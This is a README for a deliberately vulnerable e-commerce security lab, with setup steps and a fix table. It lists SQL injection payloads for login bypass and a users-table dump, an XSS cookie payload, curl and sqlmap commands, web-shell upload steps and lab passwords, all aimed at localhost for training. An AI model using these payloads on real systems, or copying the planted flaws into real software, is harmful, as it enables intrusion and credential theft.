# 🛒 OneMarketStartup — Intentionally Vulnerable E-Commerce Lab

A full-featured, **deliberately vulnerable** e-commerce website (Amazon/Flipkart-style) built for
**learning web-application security** in a safe, local environment. Practice SQL injection, XSS,
IDOR, broken access control, file-upload attacks, and info leaks against a realistic-looking store.

> ⚠️ **This application is intentionally insecure.** It contains real, exploitable vulnerabilities.
> **Run it only on localhost. Never expose it to the internet or a shared network.** Use it solely
> for education and authorized self-study. Attacking systems you don't own or lack permission to
> test is illegal.

---

## ✨ Features

A polished, modern e-commerce frontend on top of a vulnerable stack:

- **Storefront** — hero carousel, category tiles, trust badges, product grid with real product photos,
  star ratings, discount badges, "Today's Deals" countdown timer, bestsellers row, **dark mode**.
- **Shop page** — filters (category, rating, price), sort (price/rating/popularity), results count.
- **Product page** — image gallery, rating distribution bars, reviews with verified-buyer badges,
  related products, quantity stepper, Add-to-Cart / Buy-Now.
- **Cart** — slide-out cart drawer + full cart page with order summary and coupon field.
- **Checkout** — 3-step wizard (Address → Payment → Review) with progress bar.
- **Account dashboard** — profile, orders with delivery timeline, saved addresses, payment methods,
  a "Security" tab that demonstrates an info leak.
- **Admin dashboard** — overview KPIs, hand-built SVG charts (sales line, top-products bar, order
  status donut), user & order tables, add-product form, file-upload center.
- **Live search** with autocomplete suggestions, **mega menu** navigation, fully responsive + mobile.

### 🔓 Built-in vulnerabilities (for practice)

| # | Vulnerability | Where | How to trigger |
|---|---|---|---|
| 1 | **SQL Injection (auth bypass)** | `POST /api/login` (Node) | username = `admin'#` , password = anything |
| 2 | **SQL Injection (DB dump)** | `GET /api/search` (Node) | search box: `' UNION SELECT id,username,password,email,role,address FROM users -- ` |
| 3 | **SQL Injection (INSERT)** | `php/admin.php?action=addproduct` | inject in the product name field |
| 4 | **Stored XSS** | `php/reviews.php` + product page | comment: `<img src=x onerror=alert(1)>` |
| 5 | **IDOR** | `GET /api/orders/:userId` (Node) | open `orders.html`, enter another user's id |
| 6 | **Broken Access Control** | `php/admin.php` (cookie trust) | set cookie `role=admin`, reload admin page |
| 7 | **Insecure File Upload** | `php/upload.php` | upload a `.php` web shell, run it in `uploads/` |
| 8 | **Information Leak** | `GET /api/profile` (Node) | returns the password field in plaintext |

---

## 🧱 Tech stack

| Layer | Tech |
|---|---|
| Frontend | HTML5, CSS3 (design system + dark mode), vanilla JavaScript |
| Backend A (shop API) | Node.js + Express (port 3000) — login, search, cart, wishlist, orders, checkout |
| Backend B (admin + uploads) | PHP (Apache) — admin panel, reviews, file upload |
| Database | MySQL / MariaDB — `shop` database (users, products, cart, wishlist, orders, reviews) |

Two backends = two attack surfaces. The frontend talks to both (Node API on :3000, PHP on :80).

---

## 🚀 Setup

You need **Node.js** and a **PHP + MySQL** stack (XAMPP, MAMP, WAMP, or Apache/PHP/MySQL).

### 1) Get the code
```bash
git clone https://github.com/sampreeth0x/OneMarket.git
cd onemarketstartup
```

### 2) Create the database
Import the schema (creates the `shop` database, all tables, and seed data).
```bash
mysql -u root -p < schema.sql
```
(XAMPP: use `C:\xampp\mysql\bin\mysql.exe -u root -p < schema.sql`; XAMPP's default root password is empty.)

### 3) Start the Node API
```bash
cd node-api
npm install
node app.js
```
You should see `Shop API running on http://localhost:3000`.
If your MySQL root has a password, set it before starting:
```bash
# Linux/macOS
DB_PASS=toor node app.js
# Windows PowerShell
$env:DB_PASS="toor"; node app.js
```

### 4) Serve the PHP + frontend with Apache (XAMPP example)
Copy the `web/` folder into your web root, e.g. `C:\xampp\htdocs\onemarketstartup` (XAMPP),
then start **Apache** and **MySQL** from the XAMPP control panel.

> The frontend auto-detects its own location, so it works whether you place it at the web root
> (`http://localhost/`) or in a subfolder (`http://localhost/onemarketstartup/`).

If your PHP/MySQL root password isn't empty, edit `web/php/db.php` to match.

### 5) Open the site
```
http://localhost/onemarketstartup/        (or http://localhost/ if placed at the root)
```
The Node API must also be running (`node app.js`) on port 3000.

---

## 🔑 Lab accounts

| Username | Password | Role |
|---|---|---|
| `admin` | `admin123` | admin |
| `sam` | `password` | customer |
| `priya` | `priya123` | customer |
| `guest` | `guest` | customer |

---

## 💀 Attack walkthrough

See the table above. Quick start:

```bash
# 1. SQLi login bypass
curl -X POST http://localhost:3000/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin'\''#","password":"x"}'

# 2. SQLi dump the users table via search
curl -G "http://localhost:3000/api/search" \
  --data-urlencode "q=' UNION SELECT id,username,password,email,role,address FROM users -- "

# 3. Automated SQLi with sqlmap
sqlmap -u "http://localhost:3000/api/search?q=test" --dump -T users
```

In the browser:
- **XSS:** product page → review comment → `<img src=x onerror=alert(document.cookie)>`
- **IDOR:** `orders.html` → enter another user's id (1 = admin)
- **Broken auth:** `admin.html` → click "Set admin cookie" → reload
- **File upload shell:** upload `.php` → open `http://localhost/onemarketstartup/uploads/yourfile.php?c=whoami`

Tools to pair with this lab: **Burp Suite** (intercept/modify requests), **sqlmap** (automated SQLi),
**Hydra** (brute-force login), browser DevTools (DOM, cookies, localStorage).

---

## 🛡️ How to fix each vulnerability (the defense side)

| Vulnerability | Fix |
|---|---|
| SQL Injection | Use **prepared statements** (the `?` placeholders used in `/api/product/:id`) — never concatenate user input into SQL |
| XSS | Escape output (use `textContent`, not `innerHTML`) or use a sanitiser; set a strict Content-Security-Policy |
| IDOR | Authorize against the **logged-in session**, never trust an id from the URL/body |
| Brute force | Rate-limit logins, lockout after N attempts, strong password policy |
| File upload | Validate extension + MIME, rename, store outside the web root, disable script execution in uploads |
| Broken access control | Verify the role **server-side** from a session/token — never trust a client cookie |
| Info leak | Return only the fields the client needs (never passwords / hashes) |

---

## 🗂️ Project structure

```
onemarketstartup/
├── schema.sql            # database + seed data
├── node-api/              # Express shop API (port 3000)
│   ├── app.js             # all vulnerable endpoints
│   ├── db.js              # portable MySQL config (env vars)
│   └── package.json
└── web/                   # static frontend + PHP backend (Apache, port 80)
    ├── index.html  shop.html  product.html  cart.html  checkout.html
    ├── orders.html  wishlist.html  dashboard.html  admin.html  login.html  404.html
    ├── css/style.css     # design system + dark mode
    ├── js/app.js          # shared shell, components, cart drawer, live search
    ├── php/               # admin.php, reviews.php, upload.php, db.php
    └── uploads/          # (uploaded files land here — writable, intentionally executable)
```

---

## ⚖️ Legal / responsible use

This project is for **educational security training** only, in the same spirit as DVWA,
OWASP Juice Shop, and WebGoat. Only run it locally. Do not deploy it to a public server. Do not
use these techniques against any system you do not own or do not have explicit, written permission
to test. You are responsible for how you use this lab.

## 📜 License

Released for educational use. Provided "as is" without warranty.
